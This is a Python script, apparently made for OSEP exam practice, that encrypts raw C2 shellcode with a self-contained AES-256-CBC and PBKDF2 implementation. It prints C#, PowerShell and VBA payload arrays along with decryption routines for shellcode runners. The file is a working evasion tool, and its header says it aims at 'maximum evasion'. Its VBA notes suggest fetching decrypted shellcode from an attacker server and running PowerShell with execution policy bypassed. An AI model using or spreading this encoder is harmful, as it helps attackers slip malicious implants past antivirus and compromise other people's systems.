#!/usr/bin/env python3
"""
╔══════════════════════════════════════════════════════════════════════════════╗
║              AES-256-CBC SHELLCODE ENCODER - OSEP EDITION                    ║
╠══════════════════════════════════════════════════════════════════════════════╣
║  Encrypts raw shellcode with AES-256-CBC for maximum evasion                 ║
║  Uses PBKDF2 for key derivation (same as .NET Rfc2898DeriveBytes)            ║
║  Random IV generation for each encryption                                     ║
╚══════════════════════════════════════════════════════════════════════════════╝

USAGE:
  1. Generate raw shellcode from Adaptix C2:
     - Agents → Generate → Format: Shellcode → Save as agent.bin
  
  2. Encrypt shellcode:
     python3 aes_encoder.py agent.bin
     python3 aes_encoder.py agent.bin -p "MySecretPassword"
     python3 aes_encoder.py agent.bin -p "MySecretPassword" -o all
  
  3. Copy output into your C# runner

OUTPUT FORMATS:
  - csharp     : C# byte arrays (default)
  - powershell : PowerShell byte arrays
  - vba        : VBA decimal arrays
  - all        : All formats
"""

import sys
import os
import argparse
import secrets
import hashlib
import base64
from typing import Tuple

# ============================================================
# CRYPTO FUNCTIONS (Pure Python - No Dependencies!)
# ============================================================

class AES:
    """
    Pure Python AES-256-CBC implementation
    No external dependencies required!
    """
    
    # AES S-box
    SBOX = [
        0x63, 0x7c, 0x77, 0x7b, 0xf2, 0x6b, 0x6f, 0xc5, 0x30, 0x01, 0x67, 0x2b, 0xfe, 0xd7, 0xab, 0x76,
        0xca, 0x82, 0xc9, 0x7d, 0xfa, 0x59, 0x47, 0xf0, 0xad, 0xd4, 0xa2, 0xaf, 0x9c, 0xa4, 0x72, 0xc0,
        0xb7, 0xfd, 0x93, 0x26, 0x36, 0x3f, 0xf7, 0xcc, 0x34, 0xa5, 0xe5, 0xf1, 0x71, 0xd8, 0x31, 0x15,
        0x04, 0xc7, 0x23, 0xc3, 0x18, 0x96, 0x05, 0x9a, 0x07, 0x12, 0x80, 0xe2, 0xeb, 0x27, 0xb2, 0x75,
        0x09, 0x83, 0x2c, 0x1a, 0x1b, 0x6e, 0x5a, 0xa0, 0x52, 0x3b, 0xd6, 0xb3, 0x29, 0xe3, 0x2f, 0x84,
        0x53, 0xd1, 0x00, 0xed, 0x20, 0xfc, 0xb1, 0x5b, 0x6a, 0xcb, 0xbe, 0x39, 0x4a, 0x4c, 0x58, 0xcf,
        0xd0, 0xef, 0xaa, 0xfb, 0x43, 0x4d, 0x33, 0x85, 0x45, 0xf9, 0x02, 0x7f, 0x50, 0x3c, 0x9f, 0xa8,
        0x51, 0xa3, 0x40, 0x8f, 0x92, 0x9d, 0x38, 0xf5, 0xbc, 0xb6, 0xda, 0x21, 0x10, 0xff, 0xf3, 0xd2,
        0xcd, 0x0c, 0x13, 0xec, 0x5f, 0x97, 0x44, 0x17, 0xc4, 0xa7, 0x7e, 0x3d, 0x64, 0x5d, 0x19, 0x73,
        0x60, 0x81, 0x4f, 0xdc, 0x22, 0x2a, 0x90, 0x88, 0x46, 0xee, 0xb8, 0x14, 0xde, 0x5e, 0x0b, 0xdb,
        0xe0, 0x32, 0x3a, 0x0a, 0x49, 0x06, 0x24, 0x5c, 0xc2, 0xd3, 0xac, 0x62, 0x91, 0x95, 0xe4, 0x79,
        0xe7, 0xc8, 0x37, 0x6d, 0x8d, 0xd5, 0x4e, 0xa9, 0x6c, 0x56, 0xf4, 0xea, 0x65, 0x7a, 0xae, 0x08,
        0xba, 0x78, 0x25, 0x2e, 0x1c, 0xa6, 0xb4, 0xc6, 0xe8, 0xdd, 0x74, 0x1f, 0x4b, 0xbd, 0x8b, 0x8a,
        0x70, 0x3e, 0xb5, 0x66, 0x48, 0x03, 0xf6, 0x0e, 0x61, 0x35, 0x57, 0xb9, 0x86, 0xc1, 0x1d, 0x9e,
        0xe1, 0xf8, 0x98, 0x11, 0x69, 0xd9, 0x8e, 0x94, 0x9b, 0x1e, 0x87, 0xe9, 0xce, 0x55, 0x28, 0xdf,
        0x8c, 0xa1, 0x89, 0x0d, 0xbf, 0xe6, 0x42, 0x68, 0x41, 0x99, 0x2d, 0x0f, 0xb0, 0x54, 0xbb, 0x16
    ]
    
    # Round constants
    RCON = [0x01, 0x02, 0x04, 0x08, 0x10, 0x20, 0x40, 0x80, 0x1b, 0x36]
    
    def __init__(self, key: bytes):
        """Initialize AES with 256-bit key"""
        if len(key) != 32:
            raise ValueError("Key must be 32 bytes (256 bits)")
        self.key = key
        self.round_keys = self._key_expansion(key)
    
    def _key_expansion(self, key: bytes) -> list:
        """Expand the key into round keys"""
        key_words = [list(key[i:i+4]) for i in range(0, 32, 4)]
        
        for i in range(8, 60):
            temp = key_words[i-1][:]
            if i % 8 == 0:
                # RotWord + SubWord + Rcon
                temp = temp[1:] + temp[:1]
                temp = [self.SBOX[b] for b in temp]
                temp[0] ^= self.RCON[i//8 - 1]
            elif i % 8 == 4:
                temp = [self.SBOX[b] for b in temp]
            key_words.append([key_words[i-8][j] ^ temp[j] for j in range(4)])
        
        return key_words
    
    def _sub_bytes(self, state: list) -> list:
        """SubBytes transformation"""
        return [[self.SBOX[b] for b in row] for row in state]
    
    def _shift_rows(self, state: list) -> list:
        """ShiftRows transformation"""
        return [
            state[0],
            state[1][1:] + state[1][:1],
            state[2][2:] + state[2][:2],
            state[3][3:] + state[3][:3]
        ]
    
    def _xtime(self, a: int) -> int:
        """Multiply by x in GF(2^8)"""
        return ((a << 1) ^ 0x1b) & 0xff if a & 0x80 else (a << 1)
    
    def _mix_columns(self, state: list) -> list:
        """MixColumns transformation"""
        result = [[0]*4 for _ in range(4)]
        for c in range(4):
            a = [state[r][c] for r in range(4)]
            result[0][c] = self._xtime(a[0]) ^ self._xtime(a[1]) ^ a[1] ^ a[2] ^ a[3]
            result[1][c] = a[0] ^ self._xtime(a[1]) ^ self._xtime(a[2]) ^ a[2] ^ a[3]
            result[2][c] = a[0] ^ a[1] ^ self._xtime(a[2]) ^ self._xtime(a[3]) ^ a[3]
            result[3][c] = self._xtime(a[0]) ^ a[0] ^ a[1] ^ a[2] ^ self._xtime(a[3])
        return result
    
    def _add_round_key(self, state: list, round_num: int) -> list:
        """AddRoundKey transformation"""
        result = [[0]*4 for _ in range(4)]
        for c in range(4):
            key_word = self.round_keys[round_num * 4 + c]
            for r in range(4):
                result[r][c] = state[r][c] ^ key_word[r]
        return result
    
    def encrypt_block(self, block: bytes) -> bytes:
        """Encrypt a single 16-byte block"""
        if len(block) != 16:
            raise ValueError("Block must be 16 bytes")
        
        # Convert to state matrix (column-major)
        state = [[block[r + 4*c] for c in range(4)] for r in range(4)]
        
        # Initial round
        state = self._add_round_key(state, 0)
        
        # Main rounds (14 for AES-256)
        for round_num in range(1, 14):
            state = self._sub_bytes(state)
            state = self._shift_rows(state)
            state = self._mix_columns(state)
            state = self._add_round_key(state, round_num)
        
        # Final round (no MixColumns)
        state = self._sub_bytes(state)
        state = self._shift_rows(state)
        state = self._add_round_key(state, 14)
        
        # Convert back to bytes
        return bytes([state[r][c] for c in range(4) for r in range(4)])


def pkcs7_pad(data: bytes, block_size: int = 16) -> bytes:
    """PKCS7 padding"""
    pad_len = block_size - (len(data) % block_size)
    return data + bytes([pad_len] * pad_len)


def pbkdf2_sha256(password: str, salt: bytes, iterations: int, key_len: int) -> bytes:
    """
    PBKDF2 with SHA-256 (compatible with .NET Rfc2898DeriveBytes)
    """
    dk = b''
    block_num = 1
    
    while len(dk) < key_len:
        # U1 = PRF(Password, Salt || INT_32_BE(i))
        u = hmac_sha256(password.encode(), salt + block_num.to_bytes(4, 'big'))
        result = u
        
        # U2, U3, ... Uc
        for _ in range(iterations - 1):
            u = hmac_sha256(password.encode(), u)
            result = bytes(a ^ b for a, b in zip(result, u))
        
        dk += result
        block_num += 1
    
    return dk[:key_len]


def hmac_sha256(key: bytes, msg: bytes) -> bytes:
    """HMAC-SHA256"""
    block_size = 64
    
    if len(key) > block_size:
        key = hashlib.sha256(key).digest()
    
    key = key + b'\x00' * (block_size - len(key))
    
    o_key_pad = bytes(k ^ 0x5c for k in key)
    i_key_pad = bytes(k ^ 0x36 for k in key)
    
    return hashlib.sha256(o_key_pad + hashlib.sha256(i_key_pad + msg).digest()).digest()


def aes_encrypt_cbc(plaintext: bytes, key: bytes, iv: bytes) -> bytes:
    """AES-256-CBC encryption"""
    aes = AES(key)
    plaintext = pkcs7_pad(plaintext)
    
    ciphertext = b''
    prev_block = iv
    
    for i in range(0, len(plaintext), 16):
        block = plaintext[i:i+16]
        # XOR with previous ciphertext block (or IV for first block)
        block = bytes(a ^ b for a, b in zip(block, prev_block))
        encrypted_block = aes.encrypt_block(block)
        ciphertext += encrypted_block
        prev_block = encrypted_block
    
    return ciphertext


# ============================================================
# KEY DERIVATION
# ============================================================

def derive_key(password: str, salt: bytes, iterations: int = 100000) -> bytes:
    """
    Derive 256-bit key from password using PBKDF2-SHA256
    Compatible with .NET Rfc2898DeriveBytes
    """
    return pbkdf2_sha256(password, salt, iterations, 32)


# ============================================================
# OUTPUT FORMATTERS
# ============================================================

def format_csharp(encrypted: bytes, iv: bytes, salt: bytes, password: str, iterations: int) -> str:
    """Format as C# code with all required components"""
    output = []
    output.append("// ============================================================")
    output.append("// AES-256-CBC ENCRYPTED SHELLCODE")
    output.append("// ============================================================")
    output.append(f"// Password: \"{password}\"")
    output.append(f"// Iterations: {iterations}")
    output.append(f"// Salt Size: {len(salt)} bytes")
    output.append(f"// IV Size: {len(iv)} bytes")
    output.append(f"// Encrypted Size: {len(encrypted)} bytes")
    output.append("// ============================================================")
    output.append("")
    
    # Password
    output.append(f'private static string aesPassword = "{password}";')
    output.append(f'private static int aesIterations = {iterations};')
    output.append("")
    
    # Salt
    output.append(f"// Salt for key derivation ({len(salt)} bytes)")
    output.append(f"private static byte[] aesSalt = new byte[{len(salt)}] {{")
    for i in range(0, len(salt), 16):
        chunk = salt[i:i+16]
        hex_values = ','.join([f'0x{b:02x}' for b in chunk])
        if i + 16 < len(salt):
            output.append(f"    {hex_values},")
        else:
            output.append(f"    {hex_values}")
    output.append("};")
    output.append("")
    
    # IV
    output.append(f"// Initialization Vector ({len(iv)} bytes)")
    output.append(f"private static byte[] aesIV = new byte[{len(iv)}] {{")
    hex_values = ','.join([f'0x{b:02x}' for b in iv])
    output.append(f"    {hex_values}")
    output.append("};")
    output.append("")
    
    # Encrypted data
    output.append(f"// Encrypted shellcode ({len(encrypted)} bytes)")
    output.append(f"private static byte[] encryptedShellcode = new byte[{len(encrypted)}] {{")
    for i in range(0, len(encrypted), 16):
        chunk = encrypted[i:i+16]
        hex_values = ','.join([f'0x{b:02x}' for b in chunk])
        if i + 16 < len(encrypted):
            output.append(f"    {hex_values},")
        else:
            output.append(f"    {hex_values}")
    output.append("};")
    
    return '\n'.join(output)


def format_powershell(encrypted: bytes, iv: bytes, salt: bytes, password: str, iterations: int) -> str:
    """Format as PowerShell code"""
    output = []
    output.append("# ============================================================")
    output.append("# AES-256-CBC ENCRYPTED SHELLCODE")
    output.append("# ============================================================")
    output.append(f"# Password: \"{password}\"")
    output.append(f"# Iterations: {iterations}")
    output.append("# ============================================================")
    output.append("")
    
    output.append(f'$aesPassword = "{password}"')
    output.append(f'$aesIterations = {iterations}')
    output.append("")
    
    # Salt
    output.append(f"# Salt ({len(salt)} bytes)")
    output.append("[Byte[]] $aesSalt = @(")
    for i in range(0, len(salt), 16):
        chunk = salt[i:i+16]
        hex_values = ','.join([f'0x{b:02x}' for b in chunk])
        if i + 16 < len(salt):
            output.append(f"    {hex_values},")
        else:
            output.append(f"    {hex_values}")
    output.append(")")
    output.append("")
    
    # IV
    output.append(f"# IV ({len(iv)} bytes)")
    hex_values = ','.join([f'0x{b:02x}' for b in iv])
    output.append(f"[Byte[]] $aesIV = @({hex_values})")
    output.append("")
    
    # Encrypted data
    output.append(f"# Encrypted shellcode ({len(encrypted)} bytes)")
    output.append("[Byte[]] $encryptedShellcode = @(")
    for i in range(0, len(encrypted), 16):
        chunk = encrypted[i:i+16]
        hex_values = ','.join([f'0x{b:02x}' for b in chunk])
        if i + 16 < len(encrypted):
            output.append(f"    {hex_values},")
        else:
            output.append(f"    {hex_values}")
    output.append(")")
    
    return '\n'.join(output)


def format_vba(encrypted: bytes, iv: bytes, salt: bytes, password: str, iterations: int) -> str:
    """Format as VBA code (decimal format)"""
    output = []
    output.append("' ============================================================")
    output.append("' AES-256-CBC ENCRYPTED SHELLCODE")
    output.append("' ============================================================")
    output.append(f"' Password: \"{password}\"")
    output.append(f"' Iterations: {iterations}")
    output.append("' ============================================================")
    output.append("")
    
    output.append(f'Const AES_PASSWORD As String = "{password}"')
    output.append(f'Const AES_ITERATIONS As Long = {iterations}')
    output.append("")
    
    # Salt
    output.append(f"' Salt ({len(salt)} bytes)")
    output.append(f"aesSalt = Array(")
    for i in range(0, len(salt), 20):
        chunk = salt[i:i+20]
        dec_values = ', '.join([str(b) for b in chunk])
        if i + 20 < len(salt):
            output.append(f"    {dec_values}, _")
        else:
            output.append(f"    {dec_values})")
    output.append("")
    
    # IV
    output.append(f"' IV ({len(iv)} bytes)")
    dec_values = ', '.join([str(b) for b in iv])
    output.append(f"aesIV = Array({dec_values})")
    output.append("")
    
    # Encrypted data (VBA has line length limits, so we chunk it)
    output.append(f"' Encrypted shellcode ({len(encrypted)} bytes)")
    output.append("encryptedShellcode = Array( _")
    for i in range(0, len(encrypted), 20):
        chunk = encrypted[i:i+20]
        dec_values = ', '.join([str(b) for b in chunk])
        if i + 20 < len(encrypted):
            output.append(f"    {dec_values}, _")
        else:
            output.append(f"    {dec_values})")
    
    return '\n'.join(output)


# ============================================================
# DECRYPTION CODE TEMPLATES
# ============================================================

def get_csharp_decryption_code() -> str:
    """Return C# decryption code to include in runners"""
    return '''
// ============================================================
// AES DECRYPTION METHOD - Add this to your runner
// ============================================================
// Required: using System.Security.Cryptography;

private static byte[] AESDecrypt(byte[] encrypted, string password, byte[] salt, byte[] iv, int iterations)
{
    // Derive key using PBKDF2 (same as Python encoder)
    using (var keyDerivation = new Rfc2898DeriveBytes(password, salt, iterations, HashAlgorithmName.SHA256))
    {
        byte[] key = keyDerivation.GetBytes(32); // 256-bit key
        
        using (Aes aes = Aes.Create())
        {
            aes.Key = key;
            aes.IV = iv;
            aes.Mode = CipherMode.CBC;
            aes.Padding = PaddingMode.PKCS7;
            
            using (var decryptor = aes.CreateDecryptor())
            {
                return decryptor.TransformFinalBlock(encrypted, 0, encrypted.Length);
            }
        }
    }
}

// USAGE IN YOUR RUNNER:
// byte[] shellcode = AESDecrypt(encryptedShellcode, aesPassword, aesSalt, aesIV, aesIterations);
'''


def get_powershell_decryption_code() -> str:
    """Return PowerShell decryption code"""
    return '''
# ============================================================
# AES DECRYPTION FUNCTION - Add to your PowerShell runner
# ============================================================

function Invoke-AESDecrypt {
    param(
        [Byte[]]$Encrypted,
        [String]$Password,
        [Byte[]]$Salt,
        [Byte[]]$IV,
        [Int]$Iterations
    )
    
    # Derive key using PBKDF2-SHA256
    $keyDerivation = New-Object System.Security.Cryptography.Rfc2898DeriveBytes(
        $Password, $Salt, $Iterations, [System.Security.Cryptography.HashAlgorithmName]::SHA256
    )
    $key = $keyDerivation.GetBytes(32)
    
    # Create AES decryptor
    $aes = [System.Security.Cryptography.Aes]::Create()
    $aes.Key = $key
    $aes.IV = $IV
    $aes.Mode = [System.Security.Cryptography.CipherMode]::CBC
    $aes.Padding = [System.Security.Cryptography.PaddingMode]::PKCS7
    
    # Decrypt
    $decryptor = $aes.CreateDecryptor()
    $decrypted = $decryptor.TransformFinalBlock($Encrypted, 0, $Encrypted.Length)
    
    # Cleanup
    $aes.Dispose()
    $keyDerivation.Dispose()
    
    return $decrypted
}

# USAGE:
# $shellcode = Invoke-AESDecrypt -Encrypted $encryptedShellcode -Password $aesPassword -Salt $aesSalt -IV $aesIV -Iterations $aesIterations
'''


def get_vba_decryption_code() -> str:
    """Return VBA decryption guidance"""
    return '''
' ============================================================
' VBA AES DECRYPTION
' ============================================================
' VBA doesn't have native AES support. Options:
'
' OPTION 1: Use .NET via COM (Recommended)
' -----------------------------------------
' Dim aes As Object
' Set aes = CreateObject("System.Security.Cryptography.RijndaelManaged")
' ... configure and decrypt ...
'
' OPTION 2: Download decrypted shellcode
' -----------------------------------------
' Instead of decrypting in VBA, have VBA download 
' already-decrypted shellcode from your server over HTTPS
'
' OPTION 3: Use PowerShell from VBA
' -----------------------------------------
' Shell "powershell -ep bypass -c ""<your decrypt script>"""
'
' See VBA runner templates for full implementation
'''


# ============================================================
# MAIN
# ============================================================

def main():
    parser = argparse.ArgumentParser(
        description='AES-256-CBC Shellcode Encoder for OSEP',
        formatter_class=argparse.RawDescriptionHelpFormatter,
        epilog='''
Examples:
  python3 aes_encoder.py agent.bin
  python3 aes_encoder.py agent.bin -p "MySecretPassword"
  python3 aes_encoder.py agent.bin -p "MySecretPassword" -o all
  python3 aes_encoder.py agent.bin -p "MySecretPassword" -i 150000 -o csharp
        '''
    )
    
    parser.add_argument('input_file', help='Raw shellcode file (from Adaptix or msfvenom)')
    parser.add_argument('-p', '--password', default='OSEPPassword2024!', 
                        help='Encryption password (default: OSEPPassword2024!)')
    parser.add_argument('-i', '--iterations', type=int, default=100000,
                        help='PBKDF2 iterations (default: 100000)')
    parser.add_argument('-o', '--output', choices=['csharp', 'powershell', 'vba', 'all'],
                        default='csharp', help='Output format (default: csharp)')
    parser.add_argument('-s', '--save', action='store_true',
                        help='Save encrypted data to .enc file')
    
    args = parser.parse_args()
    
    # Validate input file
    if not os.path.exists(args.input_file):
        print(f"[-] Error: File not found: {args.input_file}")
        sys.exit(1)
    
    # Read shellcode
    with open(args.input_file, 'rb') as f:
        shellcode = f.read()
    
    print("╔══════════════════════════════════════════════════════════════╗")
    print("║         AES-256-CBC SHELLCODE ENCODER - OSEP                 ║")
    print("╚══════════════════════════════════════════════════════════════╝")
    print()
    print(f"[*] Input file: {args.input_file}")
    print(f"[*] Shellcode size: {len(shellcode)} bytes")
    print(f"[*] Password: {args.password}")
    print(f"[*] PBKDF2 iterations: {args.iterations}")
    print()
    
    # Generate random salt and IV
    salt = secrets.token_bytes(16)  # 128-bit salt
    iv = secrets.token_bytes(16)    # 128-bit IV (AES block size)
    
    print(f"[*] Generated random salt: {salt.hex()}")
    print(f"[*] Generated random IV: {iv.hex()}")
    print()
    
    # Derive key
    print("[*] Deriving key with PBKDF2-SHA256...")
    key = derive_key(args.password, salt, args.iterations)
    print(f"[+] Key derived: {key.hex()[:32]}...")
    print()
    
    # Encrypt
    print("[*] Encrypting shellcode with AES-256-CBC...")
    encrypted = aes_encrypt_cbc(shellcode, key, iv)
    print(f"[+] Encrypted size: {len(encrypted)} bytes")
    print()
    
    # Output based on format
    formats_to_output = [args.output] if args.output != 'all' else ['csharp', 'powershell', 'vba']
    
    for fmt in formats_to_output:
        print("=" * 70)
        print(f" {fmt.upper()} OUTPUT")
        print("=" * 70)
        
        if fmt == 'csharp':
            print(format_csharp(encrypted, iv, salt, args.password, args.iterations))
            print()
            print(get_csharp_decryption_code())
        elif fmt == 'powershell':
            print(format_powershell(encrypted, iv, salt, args.password, args.iterations))
            print()
            print(get_powershell_decryption_code())
        elif fmt == 'vba':
            print(format_vba(encrypted, iv, salt, args.password, args.iterations))
            print()
            print(get_vba_decryption_code())
        
        print()
    
    # Save encrypted data
    if args.save:
        output_file = f"{args.input_file}.aes.enc"
        with open(output_file, 'wb') as f:
            # Format: salt (16) + iv (16) + encrypted data
            f.write(salt + iv + encrypted)
        print(f"[+] Encrypted data saved to: {output_file}")
        
        # Also save metadata
        meta_file = f"{args.input_file}.aes.meta"
        with open(meta_file, 'w') as f:
            f.write(f"password={args.password}\n")
            f.write(f"iterations={args.iterations}\n")
            f.write(f"salt={salt.hex()}\n")
            f.write(f"iv={iv.hex()}\n")
            f.write(f"original_size={len(shellcode)}\n")
            f.write(f"encrypted_size={len(encrypted)}\n")
        print(f"[+] Metadata saved to: {meta_file}")
    
    print()
    print("╔══════════════════════════════════════════════════════════════╗")
    print("║                    ENCRYPTION COMPLETE                       ║")
    print("╠══════════════════════════════════════════════════════════════╣")
    print("║  Next steps:                                                 ║")
    print("║  1. Copy the encrypted data arrays to your runner            ║")
    print("║  2. Add the decryption method to your runner                 ║")
    print("║  3. Call AESDecrypt() before executing shellcode             ║")
    print("╚══════════════════════════════════════════════════════════════╝")


if __name__ == "__main__":
    main()
